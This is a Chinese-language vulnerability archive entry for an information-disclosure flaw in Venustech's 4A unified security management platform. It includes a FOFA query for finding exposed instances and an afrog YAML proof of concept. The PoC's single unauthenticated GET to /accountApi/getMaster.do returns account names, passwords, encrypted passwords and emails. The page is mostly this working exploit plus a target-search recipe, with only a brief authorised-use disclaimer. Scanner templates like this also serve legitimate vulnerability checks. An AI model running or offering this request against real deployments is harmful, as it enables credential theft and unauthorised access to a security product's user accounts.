---
title: 'venustech-4a-gtmaster-disclosure: 启明星辰-4A 统一安全管控平台 getMater 信息泄漏'
cve: ''
severity: 高危
type: ''
vendor: 启明星辰
product: 启明星辰-4A统一安全管控平台
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/venustech-4a-gtmaster-disclosure.yaml
biupoc_url: https://poc.biu.life/ti/26AQnMztS7GisdVXesyMQaMaG9HnhwO1E9W1-LkDLu2p9gJGVR8Tfw9UxK7q9X8Qx2-meApa5Rprtz9yU-ulBVwIUGN3HjuV_iDCX0qL3yV1UVKxODF3AWiGhbRUBE7VJsj3_Gru0xcacf4sXh9gJFKNM-K9h5yGlSpi
references:
- https://github.com/ibaiw/2023Hvv/blob/main/%E5%90%AF%E6%98%8E%E6%98%9F%E8%BE%B0-4A%20%E7%BB%9F%E4%B8%80%E5%AE%89%E5%85%A8%E7%AE%A1%E6%8E%A7%E5%B9%B3%E5%8F%B0%20getMater%20%E4%BF%A1%E6%81%AF%E6%B3%84%E6%BC%8F.md
- https://www.ddpoc.com/DVB-2023-4906.html
- https://gitee.com/yijingsec/2023Hvv/blob/main/%E5%90%AF%E6%98%8E%E6%98%9F%E8%BE%B0-4A%20%E7%BB%9F%E4%B8%80%E5%AE%89%E5%85%A8%E7%AE%A1%E6%8E%A7%E5%B9%B3%E5%8F%B0%20getMater%20%E4%BF%A1%E6%81%AF%E6%B3%84%E6%BC%8F.md
- https://cloud.tencent.com/developer/article/2326775
---

# venustech-4a-gtmaster-disclosure: 启明星辰-4A 统一安全管控平台 getMater 信息泄漏

> 数据来源：[BiuPoC](https://poc.biu.life/ti/26AQnMztS7GisdVXesyMQaMaG9HnhwO1E9W1-LkDLu2p9gJGVR8Tfw9UxK7q9X8Qx2-meApa5Rprtz9yU-ulBVwIUGN3HjuV_iDCX0qL3yV1UVKxODF3AWiGhbRUBE7VJsj3_Gru0xcacf4sXh9gJFKNM-K9h5yGlSpi) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：启明星辰-4A统一安全管控平台
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

FOFA: "4A 统一安全管控平台"

## PoC

```yaml
id: venustech-4a-gtmaster-disclosure

info:
  name: 启明星辰-4A 统一安全管控平台 getMater 信息泄漏
  author: zan8in
  severity: high
  verified: false
  description: |
    FOFA: "4A 统一安全管控平台"
  tags: venustech,disclosure
  created: 2023/09/03

rules:
  r0:
    request:
      method: GET
      path: /accountApi/getMaster.do
    expression: |
      response.status == 200 && 
      response.body.bcontains(b'cnname') && 
      response.body.bcontains(b'password') && 
      response.body.bcontains(b'cryptPwd') &&
      response.body.bcontains(b'authtype') &&
      response.body.bcontains(b'email')
expression: r0()
```

独立文件：[`pocs/2025/2025_venustech-4a-gtmaster-disclosure-启明星辰-4a-统一安全管控平台-getmater-信息泄漏.yaml`](../../pocs/2025/2025_venustech-4a-gtmaster-disclosure-启明星辰-4a-统一安全管控平台-getmater-信息泄漏.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/venustech-4a-gtmaster-disclosure.yaml
- https://github.com/ibaiw/2023Hvv/blob/main/%E5%90%AF%E6%98%8E%E6%98%9F%E8%BE%B0-4A%20%E7%BB%9F%E4%B8%80%E5%AE%89%E5%85%A8%E7%AE%A1%E6%8E%A7%E5%B9%B3%E5%8F%B0%20getMater%20%E4%BF%A1%E6%81%AF%E6%B3%84%E6%BC%8F.md
- https://www.ddpoc.com/DVB-2023-4906.html
- https://gitee.com/yijingsec/2023Hvv/blob/main/%E5%90%AF%E6%98%8E%E6%98%9F%E8%BE%B0-4A%20%E7%BB%9F%E4%B8%80%E5%AE%89%E5%85%A8%E7%AE%A1%E6%8E%A7%E5%B9%B3%E5%8F%B0%20getMater%20%E4%BF%A1%E6%81%AF%E6%B3%84%E6%BC%8F.md
- https://cloud.tencent.com/developer/article/2326775
